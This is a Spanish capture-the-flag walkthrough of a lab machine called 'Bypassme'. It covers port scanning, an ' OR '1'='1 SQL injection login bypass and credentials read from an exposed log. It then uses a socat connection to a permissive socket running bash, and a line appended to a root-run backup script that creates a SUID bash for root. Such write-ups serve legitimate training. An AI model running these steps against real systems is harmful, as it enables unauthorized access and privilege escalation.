# Bypassme

Dificultad: Fácil

### Reconocimiento

Empezamos comprobando conectividad con la máquina objetivo:

```bash
ping -c 1 172.17.0.2
```

Realizamos un escaneo completo de puertos TCP:

```bash
sudo nmap -sS -p- --open --min-rate 1000 -n -vvv -Pn 172.17.0.2 -oG allPorts
```

Resultado relevante:

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Lanzamos detección de versiones y scripts básicos sobre los puertos abiertos:

```bash
sudo nmap -sVC -p22,80 -vvv 172.17.0.2 -oN targeted
```

Hallazgos:

```
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
```

La web redirige a `login.php`:

```
http://172.17.0.2:80 [302 Found] -> login.php
http://172.17.0.2/login.php [200 OK] Title[Login Panel]
```

También enumeramos rutas y métodos HTTP:

```bash
whatweb http://172.17.0.2
nmap --script http-enum,http-headers,http-methods -p80 172.17.0.2 -oN http-enum
```

`http-enum` detecta `login.php` como posible panel de administración. Una búsqueda rápida con `searchsploit` para Apache 2.4.58 no aporta exploits directamente aplicables, así que el foco pasa a la aplicación web.

### Explotación

Accedemos a:

```
http://172.17.0.2/
```

y comprobamos que redirige a:

```
http://172.17.0.2/login.php
```

En el formulario de login probamos un bypass de autenticación mediante SQL Injection. El payload utilizado es:

```sql
' OR '1'='1
```

Con esto conseguimos entrar al panel de administración. Tras el login accedemos a un dashboard tipo:

```
http://172.17.0.2/welcome.php
```

En la aplicación encontramos la ruta:

```
http://172.17.0.2/index.php?page=logs/logs.txt
```

Este parámetro `page` permite cargar/leer el fichero de logs expuesto públicamente. En su contenido aparecen intentos de login y credenciales:

```
DEBUG: Trying password 'YWRtaW4xMjM='
DEBUG: Trying password 'dGVzdDEyMw=='
...
DEBUG: Trying password 'NGxiM3J0MTIz'
SUCCESS: Auth success for user 'albert'
```

La credencial válida para el usuario `albert` es:

```
albert:NGxiM3J0MTIz
```

Como el puerto SSH estaba abierto, accedemos por SSH. Si aparece un aviso de host key cambiada, eliminamos la clave antigua:

```bash
ssh-keygen -R 172.17.0.2
ssh albert@172.17.0.2
```

Introducimos la contraseña `NGxiM3J0MTIz` y obtenemos acceso como el usuario `albert`.

Comprobamos identidad y grupos:

```bash
id
groups
```

Resultado:

```
uid=1001(albert) gid=1001(albert) groups=1001(albert)
```

También revisamos `/etc/passwd` y vemos otro usuario interesante:

```
conx:x:1002:1002::/home/conx:/bin/bash
```

### Escalada de privilegios

#### Enumeración local como albert

Listamos los directorios de los usuarios:

```bash
ls -l /home/
```

Vemos el directorio de `conx` con permisos `drwx--x---` y dueño `conx:albert`. El permiso `--x` para el grupo permite atravesar el directorio (entrar si se conoce el nombre) pero no listar su contenido.

Revisamos los procesos en ejecución:

```bash
ps aux
```

Localizamos el proceso:

```
conx 54 ... socat UNIX-LISTEN:/home/conx/.cache/.sock,fork EXEC:/bin/bash
```

Hay un socket Unix que expone una shell ejecutada como `conx`. Cualquiera que pueda conectarse a ese socket obtiene una shell con esos privilegios.

#### Acceso al socket

Aunque no podemos listar `/home/conx/.cache/`, sí podemos atravesar `/home/conx` (permiso `--x` en grupo `albert`). Referenciamos la ruta exacta del socket sin navegar por ella:

```bash
ls -la /home/conx/.cache/.sock
```

Resultado:

```
srwxrw-rw- 1 conx conx ... /home/conx/.cache/.sock
```

Los permisos `rw-rw-` del socket permiten que cualquier usuario local se conecte. La lectura/escritura sobre un socket Unix da acceso al pipe de la shell.

#### Conexión y obtención de shell como conx

Ejecutamos:

```bash
socat - UNIX-CONNECT:/home/conx/.cache/.sock
```

`socat` con `-` enlaza STDIN/STDOUT al socket, y el otro extremo es `EXEC:/bin/bash`. Resultado:

```
uid=1002(conx) gid=1002(conx) groups=1002(conx)
```

Ya somos `conx`. Esto es una escalada lateral/horizontal desde `albert` a `conx` vía un servicio local mal configurado (socket demasiado permisivo) y un directorio con permiso de travesía para nuestro grupo.

#### Enumeración como conx

Sesión inicial como `conx` (uid=1002), sin sudo, sin grupos interesantes, sin SUID/SGID explotables directamente.

La búsqueda de archivos escribibles reveló:

```bash
find / -writable -type f -not -path "/proc/*" 2>/dev/null
```

Resultado:

```
/var/backups/backup.sh
```

Los permisos confirmaron el fallo:

```bash
ls -la /var/backups/backup.sh
```

Resultado:

```
-rw-rw-r-- 1 conx root 246 May 22  2025 /var/backups/backup.sh
```

Vulnerabilidad: un script propiedad de root (y por tanto ejecutado por root vía cron/anacron/systemd) era escribible por el usuario `conx`. Es un caso clásico de _writable script executed by root_.

#### Explotación del script de backup

El script contenía una tarea de backup legítima, pero al tener permiso de escritura se podía inyectar código arbitrario. Se añadió una línea al final:

```bash
echo 'cp /bin/bash /tmp/.rb && chmod 4755 /tmp/.rb' >> /var/backups/backup.sh
```

Esto crea una copia de bash con el bit SUID de root activado en la siguiente ejecución programada.

Al ejecutarse el script como root, apareció:

```bash
-rwsr-xr-x 1 root root 1446024 /tmp/.rb
```

Y se obtuvo shell privilegiada con:

```bash
/tmp/.rb -p
```

Resultado:

```
uid=0(root)
```
